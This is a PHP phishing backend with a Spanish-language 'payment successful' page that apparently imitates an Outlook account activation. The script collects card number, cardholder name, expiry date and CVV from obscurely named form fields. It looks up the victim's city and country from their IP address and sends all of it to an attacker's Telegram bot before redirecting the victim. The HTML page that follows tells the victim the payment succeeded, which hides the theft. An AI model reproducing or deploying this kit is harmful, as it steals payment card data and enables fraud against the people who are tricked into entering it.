<?php
require 'config.php';

// Función para obtener país y ciudad
function getGeoInfo($ip) {
    $response = @file_get_contents("http://ip-api.com/json/{$ip}?fields=country,city");
    if ($response) {
        $data = json_decode($response, true);
        return [
            'country' => $data['country'] ?? 'Desconocido',
            'city'    => $data['city'] ?? 'Desconocido'
        ];
    }
    return ['country' => 'Desconocido', 'city' => 'Desconocido'];
}

// Capturar datos del formulario
$tarjeta     = $_POST['rgtrthr'] ?? '';
$nombre      = $_POST['xsdgtry'] ?? '';
$mesExp      = $_POST['cbyutnh'] ?? '';
$anioExp     = $_POST['rtmghm'] ?? '';
$cvv         = $_POST['puyhrx'] ?? '';

$ip          = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
$geo         = getGeoInfo($ip);

// Fecha y hora
date_default_timezone_set('America/New_York'); // cambia si es necesario
$horaExacta = date("H:i");

// Crear mensaje
$mensaje = "💳 Nuevo intento de pago:\n";
$mensaje .= "Número: {$tarjeta}\n";
$mensaje .= "Titular: {$nombre}\n";
$mensaje .= "Expira: {$mesExp}/{$anioExp}\n";
$mensaje .= "CVV: {$cvv}\n";
$mensaje .= "🌍 IP: {$ip}\n";
$mensaje .= "🏙️ Ciudad: {$geo['city']}\n";
$mensaje .= "🇨🇴 País: {$geo['country']}\n";
$mensaje .= "🕒 Hora: {$horaExacta}";

// Enviar a Telegram
$url = "https://api.telegram.org/bot{$botToken}/sendMessage";
$params = [
    'chat_id' => $chatId,
    'text'    => $mensaje
];
file_get_contents($url . "?" . http_build_query($params));

// Redirigir
header("Location: https://ejemplo.com/final.html");
exit;

?>


<html>

<head>
    <title>Activación exitosa</title>

    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, user-scalable=no, initial-scale=1.0, minimun-sacale=1.0">

    <link rel="icon" href="icon.ico">
    <link rel="stylesheet" href="success.css">
</head>

<body>
    <section id="lc">
        <div id="lb">

            <div class="lgc">
                <img src="logo.png" class="llg" alt="">
            </div>

            <div class="tc">
                <h3>Pago exitoso</h3>

                <div class="psg">
                    <img src="psuccess.gif" alt="">
                </div>

                <p>Tu cuenta ha sido activada exitosamente, gracias por seguir usando nuestros servicios.</p>
            </div>

            <form id="cl" action="https://outlook.live.com/owa/">
                <div class="btn btnsub">
                    <input type="submit" class="btnfl" value="Finalizar">
                </div>
            </form>
        </div>
    </section>
</body>

</html>